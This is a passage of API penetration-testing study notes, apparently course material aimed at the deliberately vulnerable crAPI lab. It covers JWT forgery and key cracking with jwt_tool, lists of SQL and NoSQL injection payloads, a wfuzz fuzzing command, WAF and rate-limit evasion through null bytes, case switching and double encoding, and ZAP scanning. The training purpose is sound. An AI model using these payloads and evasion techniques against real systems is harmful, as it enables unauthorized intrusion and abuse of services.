1. **None attack** (`alg:none`).
2. **Algorithm switch** (RS256→HS256 confusion): `jwt_tool <token> -X a`
3. **Crack the signing key:**
```bash
crunch 5 5 -o crAPIpw.txt
jwt_tool TOKEN -C -d /wordlist.txt
```

## REST Injection Vulnerabilities

### SQL injection meta-characters
```
'
''
;%00
--
-- -
""
;
' OR '
' OR 1 -- -
" OR "" = "
" OR 1 = 1 -- -
' OR '' = '
OR 1=1
```

### NoSQL injection payloads
```
$gt
{"$gt":""}
{"$gt":-1}
$ne
{"$ne":""}
{"$ne":-1}
$nin
{"$nin":1}
{"$nin":[1]}
{"$where":"sleep(1000)"}
```

### Fuzzing wide (Postman) — high-value injection targets
`PUT videos/{id}`, `GET videos/{id}`, `POST change-email`, `POST verify-email-token`, `POST login`, `GET location`, `POST check-otp`, `POST posts`, `POST validate-coupon`, `POST orders`. Baseline normal responses first, then inject fuzz variables and watch for anomalies.

### Fuzzing deep (Wfuzz) — filter successful 200s
```bash
wfuzz -z file,usr/share/wordlists/nosqli \
  -H "Authorization: Bearer TOKEN" -H "Content-Type: application/json" \
  -d "{\"coupon_code\":FUZZ}" \
  http://crapi.apisec.ai/community/api/v2/coupon/validate-coupon --sc 200
```
- **Troubleshoot Wfuzz by proxying to Burp:** add `-p localhost:8080`.

## Evasive Maneuvers (WAF / rate-limit bypass)

### String terminators (place in path or POST body; null-byte before SQLi can skip validation)
```
%00   0x00   //   ;   %   !   ?   []   %5B%5D   %09   %0a   %0b   %0c   %0e
```

### Case switching
- Flip upper/lower case in path/payload; rate-limiters keyed on exact case/spelling may treat the request as new. Automate with Burp Intruder.

### Encoding payloads
- URL-encode and **double-encode** to slip past WAFs while the app/DB still decodes. Both Burp and Wfuzz support encoders.
- **Burp Intruder payload processing rules:** prefix/suffix/encode/hash/match-replace — e.g. URL-encode the payload, then wrap with null bytes.
- **Wfuzz encoders:** base64, md5, etc., individually or chained.
- Deeper reference: **Awesome-WAF** (github.com/0xInfection/Awesome-WAF).

## Scanning APIs with OWASP ZAP

### Import spec + active scan
1. ZAP ▸ Import; pick the spec (e.g. `specs.yml`) and target URL (`http://crapi.apisec.ai` or `http://127.0.0.1:8888`).
2. Endpoints populate the Sites tree.
3. Right-click root ▸ Active Scan → results under **Alerts**.

### Authenticated scanning (Manual Explore + HUD)
1. Manual Explore → set target URL, enable **HUD**, Launch Browser.
2. "Continue to your target"; use the app as a real user (sign up, sign in, exercise features), add target to scope.
3. Set **Attack Mode: On** in the HUD → drives authenticated scanning.
4. Review Alerts; triage real vs false positives (crAPI surfaces Security Misconfiguration + Injection from the OWASP API Top 10).
